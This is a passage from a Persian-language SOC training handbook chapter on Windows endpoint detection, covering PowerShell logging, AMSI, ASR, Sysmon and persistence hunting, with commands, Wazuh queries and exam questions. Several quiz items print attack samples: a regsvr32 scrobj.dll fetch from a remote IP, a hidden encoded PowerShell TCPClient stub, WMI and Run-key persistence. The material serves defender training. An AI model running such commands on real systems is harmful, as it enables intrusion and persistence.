درس : ‏StartBoundary یک deadline است، نه یک جزئیات.

### 6.7 «script block logging روشن است»

موقعیت : مشتری می‌گوید PowerShell logging کامل است و GPO آن را نشان می‌دهد.
‏junior : قبول می‌کند و PowerShell را پوشش‌داده علامت می‌زند.
‏senior : سه سؤال می‌پرسد : PowerShell 7 روی host‌ها هست و policy آن جداست؟ سرورهای 2022 هنوز feature ‏PowerShell 2.0 دارند؟ channel به SIEM می‌رسد و اندازه‌اش چقدر است؟ و با یک `pwsh -c` و یک `powershell -Version 2` روی یک host تست ثابت می‌کند.
درس : ‏logging را با تست ثابت کن، نه با policy.

## 7. خلاصه‌ی دستورها و query‌ها

| دستور یا query | ابزار | کاربرد | مثال آماده |
|---|---|---|---|
| ساخت GPO ‏logging | ‏PowerShell روی DC01 | ‏module logging، transcription، PS7، ASR audit | `.\L1-07-New-PowerShellLoggingGpo.ps1 -AsrAudit` |
| بررسی policy روی host | ‏PowerShell روی WS01 | ‏GPO رسیده؟ | `Get-ItemProperty 'HKLM:\SOFTWARE\Policies\Microsoft\Windows\PowerShell\ModuleLogging'` |
| بزرگ کردن channel | ‏`wevtutil` روی WS01 | جلوگیری از پاک شدن 4104 | `wevtutil sl Microsoft-Windows-PowerShell/Operational /ms:268435456` |
| وضعیت ASR | ‏PowerShell روی WS01 | ‏rule و حالت | `(Get-MpPreference).AttackSurfaceReductionRules_Ids` |
| ‏config ‏Sysmon | ‏Sysmon روی WS01 | ‏13 و 19 تا 21 لاگ می‌شوند؟ | `& C:\Windows\Sysmon64.exe -c \| Select-String 'RegistryEvent\|WmiEvent'` |
| شبیه‌سازی | ‏PowerShell روی WS01 | ‏telemetry هر تکنیک | `.\L1-07-Invoke-EndpointSim.ps1 -Technique EncodedPowerShell,FakeOfficeParent` |
| پاک‌سازی | ‏PowerShell روی WS01، admin | حذف همه‌ی artifact‌ها | `.\L1-07-Invoke-EndpointSim.ps1 -Cleanup` |
| ‏process tree | ‏PowerShell روی WS01 | ‏ancestor و descendant با ProcessGuid | `.\L1-07-Get-ProcessTree.ps1 -ProcessId 7716 -StartTime '2026-12-18 07:45' -EndTime '2026-12-18 08:00' -WithActivity` |
| بازسازی 4104 | ‏PowerShell روی WS01 | چسباندن تکه‌ها و hash | `.\L1-07-Get-ScriptBlock.ps1 -Contains 'DownloadString' -StartTime '2026-12-18 07:52' -OutDir C:\Cases\T-1070\sb` |
| ‏persistence diff | ‏PowerShell روی WS01، admin | تغییر نسبت به baseline | `.\L1-07-Get-PersistenceSnapshot.ps1 -Baseline C:\Lab\L1-07\persist-baseline.csv` |
| ‏decode امن | ‏Python روی SRV-LNX01 | ‏`-enc` و لایه‌های داخلی، IOC ‏defang‌شده | `python3 -I L1-07-decode-ps.py --cmdline 'powershell -nop -w hidden -enc JABu...'` |
| ‏decode از alerts.json | ‏Python روی SRV-LNX01 | همه‌ی encoded‌های یک روز | `python3 -I L1-07-decode-ps.py --wazuh-json alerts-2026-12-18.json` |
| ‏Autoruns | ‏Sysinternals روی WS01 | فهرست کامل autostart | `autorunsc64.exe -accepteula -a * -c -h -s -nobanner > C:\Cases\T-1070\autoruns-WS01.csv` |
| ‏MotW یک فایل | ‏PowerShell روی WS01 | ‏Zone.Identifier هست؟ | `Get-Content 'C:\Users\m.ahmadi\Downloads\Payroll_Adjustment_Dec2026.zip' -Stream Zone.Identifier` |
| ‏task را export و disable کن | ‏PowerShell روی WS01، Tier 2 | ‏containment با حفظ evidence | `Export-ScheduledTask -TaskName 'OneDrive Sync Health-S-1-5-21-1587564213-3092312768-3042459991-1142' > C:\Cases\T-1070\task.xml; Disable-ScheduledTask -TaskName 'OneDrive Sync Health-S-1-5-21-1587564213-3092312768-3042459991-1142'` |
| همه‌ی alert‌های این فصل | ‏Wazuh Threat Hunting | نمای کلی | `agent.name:WS01 and rule.groups:l107` |
| ‏Office child | ‏Wazuh | ‏alert‌های 101700 و 101701 | `rule.id:(101700 or 101701)` |
| ‏4104 یک host | ‏Wazuh | متن script block | `agent.name:WS01 and data.win.system.eventID:4104` |
| ‏task ساخته‌شده | ‏Wazuh | ‏4698 و 106 | `agent.name:WS01 and (data.win.system.eventID:4698 or data.win.system.eventID:106)` |
| ‏WMI | ‏Wazuh | ‏Sysmon 19 تا 21 | `rule.id:(101728 or 101729)` |
| ‏AMSI | ‏Wazuh | تشخیص‌های AMSI بدون تست | `rule.id:101740 and not rule.groups:l107_test` |
| ‏ASR | ‏Wazuh | ‏1121 و 1122 | `rule.id:101742` |
| ‏IOC در همه‌ی host‌ها | ‏Wazuh | ‏scope | `data.win.eventdata.queryName:"update.payroll-notice.example" or data.win.eventdata.destinationIp:"198.51.100.23"` |
| شبکه‌ی یک host | ‏Security Onion Hunt | اتصال به مقصد | `source.ip:10.10.10.21 AND destination.ip:198.51.100.23` |
| ‏HTTP بدون UA به .ps1 | ‏Security Onion Hunt | ‏hunt ‏cradle ِ WebClient | `event.dataset:http AND url.original:*.ps1 AND NOT _exists_:user_agent.original` |
| ‏logtest | ‏Wazuh manager | کدام rule روی event می‌نشیند | ‏API ‏logtest با `log_format eventchannel` (L1-02 بخش 3.7.4) |
| ‏rule داخلی | ‏Wazuh manager | ‏ID‌های shadowing | `grep -n 'id="92057"\|id="92072"' /var/ossec/ruleset/rules/0800-sysmon_id_1.xml` |
| ‏PowerShell 2.0 روی DC01 | ‏PowerShell روی DC01 | ‏feature هنوز نصب است؟ | `Get-WindowsFeature PowerShell-V2` |
| ‏isolate با firewall میزبان | ‏PowerShell روی WS01، admin، با تأیید Tier 2 | ‏containment بدون EDR، Wazuh وصل می‌ماند | `.\L1-07-Set-HostIsolation.ps1 -Enable` و برگشت با `-Disable` |
| ‏MotW بعد از استخراج | ‏PowerShell روی WS01 | ‏7-Zip ‏Zone.Identifier را منتقل کرد؟ | `Get-Item 'C:\Users\m.ahmadi\AppData\Local\Temp\7zO4A1C2E5B\Payroll_Adjustment_Dec2026.docm' -Stream *` |
| ‏WMIC روی host | ‏PowerShell روی WS01 | ‏wmic.exe هنوز هست؟ | `Get-WindowsCapability -Online -Name WMIC*` |

## 8. سؤال‌های آزمون

اول همه را حل کن. پاسخ‌نامه آخر فصل است، بعد از بخش 10.

1. ‏(چندگزینه‌ای، آسان) یک scheduled task در زمان trigger اجرا می‌شود. در Sysmon 1، `ParentImage` ِ action آن معمولاً چیست؟
   الف) `C:\Windows\System32\schtasks.exe`
   ب) `C:\Windows\System32\svchost.exe` با command line ‏`-k netsvcs -p -s Schedule`
   ج) process ای که task را ساخته
   د) `C:\Windows\System32\taskhostw.exe` همیشه

2. ‏(چندگزینه‌ای، آسان) مهاجم `certutil.exe` را به `C:\Users\Public\upd.exe` کپی کرده و با آن دانلود می‌کند. کدام field در Sysmon 1 هنوز «certutil» را نشان می‌دهد؟
   الف) `Image`
   ب) `Description` و `OriginalFileName`
   ج) `CurrentDirectory`
   د) `ParentImage`

3. ‏(کوتاه) یک همکار base64 ِ یک `-EncodedCommand` را با UTF-8 decode کرده و خروجی‌اش پر از `.` یا `\0` بین حرف‌هاست. چرا؟ درستش چیست؟

4. ‏(خواندن داده) بدون decode کامل، از این دو شروع base64 چه می‌فهمی؟
   - ‏`powershell -enc JABjAD0ATgBlAHcALQBPAGIAagBlAGMAdAAg...`
   - ‏`powershell -enc SQBFAFgAIAAoAE4AZQB3AC0ATwBiAGoAZQBjAHQA...`

5. ‏(چندگزینه‌ای) یک macro با COM یا PowerShell ‏`Register-ScheduledTask` یک task ساخته. کدام منبع حتماً آن را ثبت می‌کند، به شرط audit policy ‏BASE-01؟
   الف) Sysmon 1 برای `schtasks.exe`
   ب) Security 4698
   ج) System 7045
   د) Sysmon 19

6. ‏(کوتاه) فرق 4103 و 4104 چیست؟ کدام داده‌ی حساس بیشتری دارد و چرا؟

7. ‏(خواندن log) این Sysmon 1 را بخوان. کدام rule ‏L1-07 fire می‌کند و verdict اولیه‌ات چیست؟

```text
Event ID 1    UtcTime: 2026-12-19 09:41:07.312   Computer: WS02.corp.internal
Image:            C:\Users\Public\Documents\EXCEL.EXE
Description:      Windows Command Processor
OriginalFileName: Cmd.Exe
CommandLine:      C:\Users\Public\Documents\EXCEL.EXE /d /c whoami /groups
ParentImage:      C:\Windows\System32\wscript.exe
User:             CORP\s.rahimi
IntegrityLevel:   Medium
```

8. ‏(نوشتن rule) یک rule ‏Wazuh با ID ‏101750 و level 12 بنویس که وقتی Sysmon 1 یک `powershell.exe`، `pwsh.exe` یا `cmd.exe` با parent ‏`WmiPrvSE.exe` ثبت می‌کند fire شود. ‏parent‌ها و سبک field‌ها مثل rule‌های `L1-07-wazuh-rules.xml` باشد. یک خط بنویس که چرا level ‏12 و نه 15.

9. ‏(نوشتن query) در Wazuh ‏Threat Hunting، query ای بنویس که همه‌ی 4104 های WS01 در 24 ساعت گذشته را که `DownloadString` دارند پیدا کند. یک دام این query را بگو.

10. ‏(چندگزینه‌ای) rule ‏ASR ‏`d4f940ab-401b-4efc-aadc-ad5f3c50688a` در حالت Audit است و Word یک PowerShell می‌سازد. در `Microsoft-Windows-Windows Defender/Operational` کدام event می‌آید؟
    الف) 1116
    ب) 1121
    ج) 1122
    د) 5007

11. ‏(کوتاه) ‏Defender یک 1116 با `Detection Source: AMSI` و `Process Name` ‏`powershell.exe` ثبت کرده. چرا این به‌تنهایی نشان نمی‌دهد «هیچ چیزی اجرا نشد»؟ دو دلیل.

12. ‏(خواندن log) این Sysmon 13 را بخوان. چه چیزی می‌گوید و قدم بعدی تو چیست؟

```text
Event ID 13   UtcTime: 2026-12-19 14:02:55.418   Computer: WS02.corp.internal
EventType:    SetValue
Image:        C:\Windows\System32\WindowsPowerShell\v1.0\powershell.exe
TargetObject: HKU\S-1-5-21-1587564213-3092312768-3042459991-1143\Software\Microsoft\Windows\CurrentVersion\Run\OneDriveStandaloneUpdate
Details:      C:\Users\s.rahimi\AppData\Roaming\Microsoft\Updates\odsu.exe /silent
User:         CORP\s.rahimi
```

13. ‏(کوتاه) مشتری می‌گوید «script block logging با GPO روی همه‌ی host‌ها روشن است». سه نقطه‌ی کور را نام ببر که این جمله آن‌ها را پوشش نمی‌دهد.

14. ‏(چندگزینه‌ای) `regsvr32.exe /s /n /u /i:http://10.10.99.5/a.sct scrobj.dll` در ATT&CK v20.1 کدام است؟
    الف) T1218.011
    ب) T1218.010
    ج) T1218.005
    د) T1547.001

15. ‏(کوتاه) سه منبع telemetry برای نصب یک service نام ببر. کدام یک «چه کسی» را می‌گوید، کدام بدون audit policy هم هست، و `Image` در Sysmon 13 آن چیست؟

16. ‏(مصاحبه‌ای، از بینش 6.1) ‏SOC lead : «یک alert ‏AMSI داریم با action ‏Blocked. ‏Defender کارش را کرده، ticket را ببند.» چه جواب می‌دهی؟ چه چیزی را قبل از بستن نشان می‌دهی؟

17. ‏(مصاحبه‌ای، از بینش 6.3) یک rule ‏«persistence با scheduled task» روی `schtasks.exe /create` در Sysmon 1 هشت ماه است fire نکرده. مدیرت می‌گوید «پس task مخربی نداشتیم». جوابت چیست و چطور ثابتش می‌کنی؟

18. ‏(مصاحبه‌ای، از بینش 6.5 و 6.6) task مخرب را پیدا کرده‌ای که 12 دقیقه‌ی دیگر اجرا می‌شود. همکارت می‌گوید «`Unregister-ScheduledTask` بزن و host را restart کن». به ترتیب چه کار می‌کنی؟

19. ‏(سناریو) دوشنبه 4 ژانویه 2027، ساعت 08:01. rule ‏101700 روی WS02 :

```text
ParentImage:       C:\Program Files\Microsoft Office\root\Office16\EXCEL.EXE
ParentCommandLine: "C:\Program Files\Microsoft Office\Root\Office16\EXCEL.EXE" "\\DC01\Finance$\Close\MonthEnd_Close.xlsm"
Image:             C:\Windows\System32\cmd.exe
CommandLine:       C:\Windows\system32\cmd.exe /c ""\\DC01\Finance$\Close\export_gl.bat" 202612"
User:              CORP\s.rahimi
```

همین alert در ticket‌های قدیمی هم هست : 1 دسامبر و 1 نوامبر، هر دو حدود 08:00، هر دو بسته با «BTP، کار ماهانه‌ی مالی». تیم مالی می‌خواهد alert خاموش شود. ‏(الف) قبل از BTP چه چیزی را چک می‌کنی؟ ‏(ب) استثنای tuning را چطور می‌نویسی؟ ‏(ج) چه چیزی را هرگز در استثنا نمی‌گذاری؟

20. ‏(سناریو) سه‌شنبه 5 ژانویه 2027، ساعت 02:14 UTC. ‏rule‌های 101728 و 101729 روی WS02 :

```text
Event ID 20   UtcTime: 2027-01-05 02:14:09.551   User: CORP\it.admin
Name: "WinSATHealth"   Type: Command Line
Destination: "C:\\Windows\\System32\\WindowsPowerShell\\v1.0\\powershell.exe -nop -w hidden -enc JABzAD0ATgBlAHcALQBPAGIAagBlAGMAdAAgAE4AZQB0AC4AUwBvAGMAawBlAHQAcwAuAFQAQwBQAEMAbABpAGUAbgB0AA..."
Event ID 21   UtcTime: 2027-01-05 02:14:09.570   User: CORP\it.admin
Consumer: "CommandLineEventConsumer.Name=\"WinSATHealth\""   Filter: "__EventFilter.Name=\"WinSATHealth\""
```

هیچ change ticket ای برای آن ساعت نیست. ‏it.admin حساب admin محلی WS01 و WS02 است (L1-03). قدم‌های بعدی را به ترتیب بنویس، severity را بگو، و بگو چرا این ticket فقط درباره‌ی WS02 نیست.

## 9. سؤال‌های مصاحبه

پاسخ‌ها در پاسخ‌نامه‌ی مصاحبه، آخر فصل.

1. ‏[L1] ‏LOLBin چیست؟ چرا مهاجم از آن استفاده می‌کند و تو چطور تشخیصش می‌دهی بدون این‌که صف پر شود؟
2. ‏[L1] یک alert داری : «Word یک PowerShell ساخت». قدم به قدم بگو چه می‌کنی.
3. ‏[L1] ‏PowerShell script block logging چیست، event آن کجا ثبت می‌شود و چرا برای triage مهم است؟
4. ‏[L1] ‏AMSI چیست؟
5. ‏[L2] چهار روش رایج persistence در ویندوز را بگو. برای هر کدام بگو کدام telemetry آن را نشان می‌دهد.
6. ‏[L2] یک process با parent ‏`explorer.exe` اجرا شده. یعنی کاربر خودش اجرایش کرده؟
7. ‏[L2] ‏SCCM روزانه صدها PowerShell با `-EncodedCommand` اجرا می‌کند و rule تو صف را پر کرده. چه می‌کنی؟
8. ‏[L2] فرق یک EDR تجاری با Sysmon به‌علاوه‌ی یک SIEM چیست؟ کدام را به یک مشتری کوچک پیشنهاد می‌کنی؟
9. ‏[L2] چطور به یک مشتری ثابت می‌کنی PowerShell logging واقعاً کار می‌کند؟
10. ‏[L2] از lab خودت بگو : یک شبیه‌سازی که telemetry اش انتظارت را غلط درآورد.
11. ‏[L3] می‌خواهی rule ‏ASR «Block all Office applications from creating child processes» را روی 2000 endpoint در حالت Block بگذاری. برنامه‌ات چیست؟
12. ‏[L3] از کجا می‌فهمی یک مهاجم telemetry ‏PowerShell را روی یک host کور کرده؟
13. ‏[L3] یک host آلوده پیدا شده. کی isolate می‌کنی و کی عمداً صبر می‌کنی و نگاه می‌کنی؟

## 10. افزوده‌ها

### 10.1 نسخه‌ها و چیزهایی که در جست‌وجو چک شد

این فصل «Web search: required» بود، بدون baseline check. با این حال هر نسخه‌ای که فصل به آن تکیه دارد، با منبع فعلی مقایسه شد (12 دسامبر 2026). ‏baseline ‏lab تغییر نکرد.

| مورد | آنچه فصل استفاده می‌کند | وضعیت فعلی در منبع | اثر روی این فصل |
|---|---|---|---|
| ‏Sysmon | ‏15.21، schema 4.91 (L1-03) | منابع ناهمخوان‌اند : NXLog (اوت 2026) نسخه‌ی فعلی را 15.21 (17 ژوئن 2026) می‌گوید؛ یک منبع ثانویه 15.22 (10 سپتامبر 2026) را گزارش کرده. صفحه‌ی Sysinternals را خودت ببین | هیچ field ای در این فصل به تفاوت 15.21 و 15.22 وابسته نیست. ‏schema را با `Sysmon64.exe -s` بخوان |
| ‏Sysmon داخلی ویندوز | ‏standalone ‏Sysmon (L1-03) | ‏Sysmon حالا یک optional feature ویندوز هم هست و هم‌زیستی با standalone پشتیبانی نمی‌شود (Microsoft Learn) | بدون تغییر. اسکریپت L1-03 همین را چک می‌کند |
| ‏Wazuh | ‏4.14.11 | ‏4.14.11، ‏25 نوامبر 2026، آخرین 4.14 در release notes | بدون تغییر |
| ‏MITRE ATT&CK | ‏v20.1 | ‏T1685 «Disable or Modify Tools» زیر TA0112 ‏Defense Impairment در سایت رسمی تأیید شد. صفحه‌ی release notes ‏v20 را این بار باز نکردم | ‏mapping‌های T1685 درست‌اند |
| ‏PowerShell 2.0 | حذف از 24H2 | ‏KB5065506 : حذف از Windows 11 24H2 از اوت 2025 و از Server 2025 از سپتامبر 2025 | ‏DC01 (Server 2022) هنوز در خطر است. rule ‏101734 بی‌کار نیست |
| ‏WMIC | متن اولیه : «FoD» | ‏KB5067470 : از preview اوت 2026 روی 24H2 و 25H2 کاملاً حذف شده، دیگر FoD نیست | بخش 2.3 اصلاح شد |
| ‏4698 field‌های اضافه | متن اولیه : «وابسته به build» | از Windows 10 1903 مستند شده (Microsoft Learn) | بخش 2.7 و 4.3 اصلاح شد |
| ‏ASR event‌ها | ‏1121، 1122، 1129 | تأیید شد (Microsoft Learn، ASR Windows events). ‏5007 همراه آن برای تغییر تنظیم | بدون تغییر |
| ‏7-Zip و MotW | متن اولیه : «بسته به نسخه» | از 22.00 قابلیت هست، پیش‌فرض خاموش، سوئیچ `-snz` و گزینه‌ی GUI | بخش 2.4 و 4.3 اصلاح شد |
| ‏Office macro از اینترنت | ‏block پیش‌فرض | تأیید شد. فقط Office ویندوز. MotW روی FAT32 ذخیره نمی‌شود | بدون تغییر. USB با FAT32 یک راه دیگر بی MotW است |

### 10.2 افزوده‌های این فصل

- ‏**افزوده** : ‏rule ‏101743 در `L1-07-wazuh-rules.xml` : تغییر کلید `HKLM\SOFTWARE\Microsoft\AMSI\Providers` با Sysmon 12 و 13، به‌جز binary‌های خود Defender. دلیل : بخش 2.6، خانواده‌ی «تغییر provider». اول با `Sysmon64.exe -c | Select-String -Pattern AMSI` ببین config تو این کلید را log می‌کند.
- ‏**افزوده** : ‏AMSI در health check هفتگی. روی WS01 با کاربر عادی : `.\L1-07-Invoke-EndpointSim.ps1 -Technique AmsiTest`. بعد در Wazuh : `rule.id:101741 and agent.name:WS01`. اگر نیامد، زنجیره‌ی PowerShell ← AMSI ← Defender ← agent در یک نقطه شکسته است. این را به جدول نگهداری as-built ‏L1-03 اضافه کن.
- ‏**افزوده** : `L1-07-Set-HostIsolation.ps1`. دلیل : بخش 2.8 گفت lab دکمه‌ی isolate ندارد، و containment ‏T-1070 به آن نیاز داشت. اسکریپت default را Block می‌کند، allow rule‌های موجود را ذخیره و غیرفعال می‌کند، و فقط Wazuh ‏(TCP 1514 و 1515) و DC01 را باز می‌گذارد. دلیل غیرفعال کردن : در Windows Defender Firewall ‏block rule بر allow rule غلبه می‌کند، پس «همه را block کن جز Wazuh» با block rule ساخته نمی‌شود. محدودیت : admin روی host آن را برمی‌گرداند. EDR واقعی نیست. هیچ‌وقت روی host مشتری بدون runbook و تأیید.
- ‏**افزوده** : اتصال اسکریپت isolation به Wazuh active response عمداً انجام نشد. دلیل : isolate خودکار یک workstation روی یک alert تنها، یعنی یک false positive کاربر را از کار می‌اندازد. اول دستی، با تصمیم انسان. در L3 دوباره بررسی می‌شود.
- ‏**افزوده** : اندازه‌ی `Microsoft-Windows-PowerShell/Operational` برای همه‌ی host‌ها. ساده‌ترین راه در lab : یک خط به startup script ‏GPO ‏`L1-07-PowerShell-Logging` :

```powershell
# Computer startup script, runs as SYSTEM. 256 MB for the PowerShell channels.
wevtutil.exe sl Microsoft-Windows-PowerShell/Operational /ms:268435456
wevtutil.exe sl "Windows PowerShell" /ms:67108864
```

  تأیید روی WS01 : `wevtutil gl Microsoft-Windows-PowerShell/Operational` و خط `maxSize: 268435456`. ‏policy ‏ADMX مخصوص اندازه‌ی این channel را پیدا نکردم؛ startup script عمداً انتخاب شد.
- ‏**افزوده** : transcript روی share فقط-نوشتنی، برای محیط مشتری. در lab محلی ماند (بخش 3.1). شکل پیشنهادی : یک share روی یک file server (نه DC)، مثلاً `\\FS01\PSTranscripts$`، که کاربرها و کامپیوترها فقط بتوانند فایل بسازند و append کنند و نتوانند بخوانند یا پاک کنند، و فقط گروه SOC بخواند. ‏transcript با هویت کاربری نوشته می‌شود که PowerShell را اجرا کرده، پس حق ساختن فایل باید برای کاربرها هم باشد. ‏ACL دقیق را در lab تست نکرده‌ام (بخش 10.4). ‏`OutputDirectory` در GPO به همان UNC اشاره می‌کند. اثر جانبی : اگر share در دسترس نباشد، transcript نوشته نمی‌شود.
- ‏**افزوده** : Protected Event Logging را در این lab روشن نکن، و نزد مشتری فقط با طراحی. دلیل : ‏about_Logging_Windows آن را برای استفاده‌ی جدی از script block logging توصیه می‌کند، چون 4104 ممکن است secret داشته باشد. ولی اگر متن 4104 با certificate رمز شود، Wazuh متن رمزشده را می‌بیند و rule‌های 101730، 101731 و 101736 دیگر هیچ چیزی را match نمی‌کنند، مگر این‌که collector قبل از SIEM آن را با `Unprotect-CmsMessage` باز کند. این یک trade-off ‏privacy در برابر detection است و باید با مشتری مکتوب شود.
- ‏**افزوده** : ‏hunt ‏HTTP بدون User-Agent به فایل `.ps1`، در Security Onion Hunt : `event.dataset:http AND url.original:*.ps1 AND NOT _exists_:user_agent.original`. دلیل : ‏`Net.WebClient` به‌صورت پیش‌فرض UA نمی‌فرستد (بخش 4.3، گام 5). نام field‌ها را با یک رکورد http در SO خودت مقایسه کن (بخش 10.4).
- ‏**افزوده** : انتقال MotW در 7-Zip برای مشتری‌هایی که 7-Zip دارند. منبع SANS ISC می‌گوید تنظیم GUI در `HKCU\SOFTWARE\7-Zip\Options` با value ‏`WriteZoneIdExtract` ذخیره می‌شود (1 همه‌ی فایل‌ها، 2 فقط Office). با GPO Preferences ‏Registry آن را روی 1 بگذار. این از یک منبع است؛ روی یک host تست کن و با `Get-Item -Stream Zone.Identifier` روی یک فایل استخراج‌شده ثابتش کن (بخش 10.4).
- ‏**افزوده** : ‏`L1-07-endpoint-triage-checklist.md`، یک صفحه کنار چک‌لیست L1-01، L1-05 و L1-06.
- ‏**افزوده** : `L1-07-decode-ps.py` لایه‌های تو در توی `-EncodedCommand` و `FromBase64String` را بدون اجرا باز می‌کند و IOC‌ها را defang‌شده چاپ می‌کند. دلیل : بینش 6.2. هیچ رشته‌ای به سایت آنلاین نمی‌رود.
- ‏**افزوده** : `L1-07-Get-ScriptBlock.ps1` تکه‌های یک 4104 بزرگ را با `ScriptBlockId` و `MessageNumber` به هم می‌چسباند و نبودن یک تکه را گزارش می‌کند. دلیل : بخش 5، «4104 ناقص».
- ‏**افزوده** : پیشنهاد ردیف تازه برای as-built ‏L1-03 (خودت اعمال کن، بیرون از `L1-07/` چیزی عوض نشد) :
  - بخش 6 : ‏GPO ‏`L1-07-PowerShell-Logging` روی OU=Workstations و OU=Domain Controllers، ‏ASR ‏d4f940ab در Audit.
  - بخش 5 : ‏source‌های تازه : `Windows PowerShell` ‏(400، 403)، `PowerShellCore/Operational`، Defender با 1121، 1122، 1129.
  - بخش 11 : ‏AMSI test هفتگی و ‏`wevtutil gl` ماهانه.
  - ‏rule‌های L1-07 : ‏101700 تا 101743.
- ‏**افزوده** : پیشنهاد ثبت در `HANDBOOK_STATE.md` (کار runner) : ‏rule‌های 101700 تا 101743 و ID ‏101750 برای پاسخ سؤال 8، SID فرضی `...-1143` برای s.rahimi، ‏ticket ‏T-1070 با IOC‌های بخش 4.4، و Application event source‌های `L107Isolation` (200، 201، 202).

### 10.3 منابع چک‌شده

| منبع | چه چیزی را تأیید کرد |
|---|---|
| ‏Microsoft Support، KB5065506 «PowerShell 2.0 removal from Windows» | حذف PowerShell 2.0 از Windows 11 24H2 (اوت 2025) و Server 2025 (سپتامبر 2025)؛ اثر نداشتن روی 5.1 و 7.x |
| ‏Microsoft Support، KB5067470 «WMIC removal from Windows» | ‏WMIC در 23H2 و 24H2 غیرفعال پیش‌فرض، حذف در ارتقا به 25H2، حذف کامل از preview اوت 2026 |
| ‏Microsoft Learn، Attack surface reduction rules reference | ‏GUID ‏`d4f940ab-401b-4efc-aadc-ad5f3c50688a` و دامنه‌ی rule (Word، Excel، PowerPoint، OneNote، Access) |
| ‏Microsoft Learn، Attack surface reduction Windows events | ‏1121 ‏block، 1122 ‏audit، 1129 ‏override در Warn، همه در Defender/Operational؛ 5007 برای تغییر تنظیم |
| ‏Microsoft Learn، «AMSI demonstrations with Microsoft Defender for Endpoint» | رشته‌ی تست رسمی AMSI و نام تشخیص `Virus:Win32/MpTest!amsi` |
| ‏Microsoft Learn، about_Logging_Windows | ‏`PowerShellCore/Operational`، ‏4104، مسیر policy زیر `HKLM:\Software\Policies\Microsoft\PowerShellCore\ScriptBlockLogging`، اجرای `$PSHOME\RegisterManifest.ps1`، توصیه‌ی Protected Event Logging |
| ‏Microsoft Learn، event 4698 | ‏field‌های `ClientProcessStartKey`، `ClientProcessId`، `ParentProcessId`، `RpcCallClientLocality`، `FQDN` از Windows 10 1903 (Event Version 1) |
| ‏Microsoft Learn، «Macros from the internet are blocked by default in Office» | ‏block پیش‌فرض macro با MotW، فقط Office ویندوز، نبود MotW روی FAT32 |
| ‏Microsoft Learn، Sysmon (Sysinternals و optional feature ویندوز) | ‏Sysmon داخلی ویندوز و پشتیبانی نشدن هم‌زیستی با standalone |
| ‏NXLog، «Sysmon event IDs» (اوت 2026)، و یک راهنمای Tech Insider | نسخه‌ی فعلی Sysmon؛ دو منبع ناهمخوان (15.21 و 15.22). فقط برای تأیید، نه مرجع |
| ‏MITRE ATT&CK، TA0112 و T1685 | ‏T1685 «Disable or Modify Tools» زیر Defense Impairment |
| ‏Wazuh documentation، release notes ‏4.14.11 | ‏4.14.11 در 25 نوامبر 2026 |
| ‏SANS ISC diary 28810 «7-Zip & MoW» و Bitdefender | ‏7-Zip ‏22.00، پیش‌فرض خاموش، `-snz`، گزینه‌ی «Propagate Zone.Id stream»، value ‏`WriteZoneIdExtract` (فقط از یک منبع) |
| ‏CrowdStrike، «Investigating PowerShell: Command and Script Logging» (2016) | ثبت خودکار script block‌های مشکوک در 4104 حتی بدون policy. منبع vendor، قدیمی |
| ‏Microsoft Q&A درباره‌ی Sysmon 13.30 تا 13.33 و gist ‏manifest ‏Sysmon | وجود `ParentUser` در ProcessCreate؛ نسخه‌ای که آن را اضافه کرد پیدا نشد |
| ‏Wazuh ruleset روی GitHub، tag ‏v4.14.1 | ‏ID‌های داخلی 60228، 61138، 61603، 61615، 61648، 61649، 91801، 91802، 91809، 91837، 92047، 92057، 92072، 92075، 62123. این‌ها در اولین نوبت نوشتن فصل از مخزن خوانده شدند؛ در این نوبت جست‌وجوی وب آن‌ها را دوباره پیدا نکرد. با `grep` بخش 7 روی manager خودت تأیید کن |

جست‌وجوها فقط برای مستندات دفاعی بود. هیچ کد bypass، exploit یا نمونه‌ی بدافزار جست‌وجو یا باز نشد.

### 10.4 جزئیات نامطمئن، برای تأیید در lab

1. ‏rule ID‌های داخلی Wazuh و سطح‌شان (فهرست بالا) روی 4.14.11 : `grep -rn 'id="92057"' /var/ossec/ruleset/rules/`. اگر یکی نبود، `wazuh-analysisd -t` خطا می‌دهد.
2. ‏shadowing : هر شبیه‌سازی بخش 3 را با API ‏logtest ‏(log_format eventchannel) بزن و rule نهایی را ببین، به‌خصوص Sysmon 13 که rule‌های داخلی زیادی دارد.
3. نام field‌ها در Wazuh : `win.eventdata.imagePath` در 7045، `win.eventdata.taskContent` در 4698، `win.eventdata.payload` در 4103، `win.eventdata.scriptBlockText` در 4104، و `data.win.system.processID` برای query بخش 4.3.
4. این‌که `TaskContent` در 4698 بعد از decode در Wazuh به شکل XML خام می‌آید یا escape‌شده (`&lt;Command&gt;`).
5. ‏event ‏400 در log کلاسیک : rule ‏101734 روی `win.system.message` با `EngineVersion=2.` کار می‌کند یا نه، و این‌که 60009 parent درست است.
6. نسخه‌ای از Sysmon که `ParentUser` را اضافه کرد.
7. رفتار 4688 در parent PID spoofing.
8. ‏GUID‌های دو rule ‏ASR دیگر (`92e97fa1-...` و `3b576869-...`) را در این نوبت چک نکردم.
9. شکل دقیق field‌های 1121 و 1122 (`ID`، `Path`، `Process Name`) و این‌که Defender آن‌ها را با کدام Level می‌نویسد (برای parent‌های 62100 تا 62102).
10. شکل `Path` با پیشوند `amsi:` و مقدار `Severity` در 1116 ِ تست AMSI.
11. ثبت خودکار 4104 با Level ‏Warning بدون policy روی PowerShell 5.1 فعلی (منبع 2016 است).
12. این‌که 4104 برای script block ای که AMSI متوقف کرد هم نوشته می‌شود (در سناریو فرض شده).
13. اندازه‌ی پیش‌فرض `PowerShell/Operational` (حدود 15 MB از حافظه).
14. ‏`Service Name` در 7045 : نام نمایشی یا نام کوتاه.
15. متن دقیق پیام WMI-Activity 5861.
16. ‏user agent ِ certutil ‏(`CertUtil URL Agent` و `Microsoft-CryptoAPI/10.0`) و تعداد درخواست‌ها برای یک دانلود.
17. این‌که Defender با تنظیم پیش‌فرض `certutil -urlcache` را block می‌کند و با چه نامی.
18. رسیدن آرگومان‌ها از `rundll32 shell32.dll,ShellExec_RunDLL` به child.
19. موارد دیگر استفاده از AMSI (.NET 4.8 assembly load و XLM) که فقط از منابع community آمده.
20. معنی `RpcCallClientLocality` در 4698.
21. ‏value ‏`WriteZoneIdExtract` ِ 7-Zip و مقدارهایش (یک منبع).
22. ‏ACL ‏share فقط-نوشتنی برای transcript، و این‌که transcription روی UNC با هویت کاربر کار می‌کند.
23. ‏`L1-07-Set-HostIsolation.ps1` : تست نشده. روی snapshot اجرا کن و ثابت کن agent ‏002 ‏Active می‌ماند. رفتار `Set-NetFirewallProfile -Enabled` با مقدار رشته‌ای `True` ذخیره‌شده در JSON را هم ببین.
24. نام field‌های Security Onion ‏(`url.original`، `user_agent.original`) در 2.4.211.
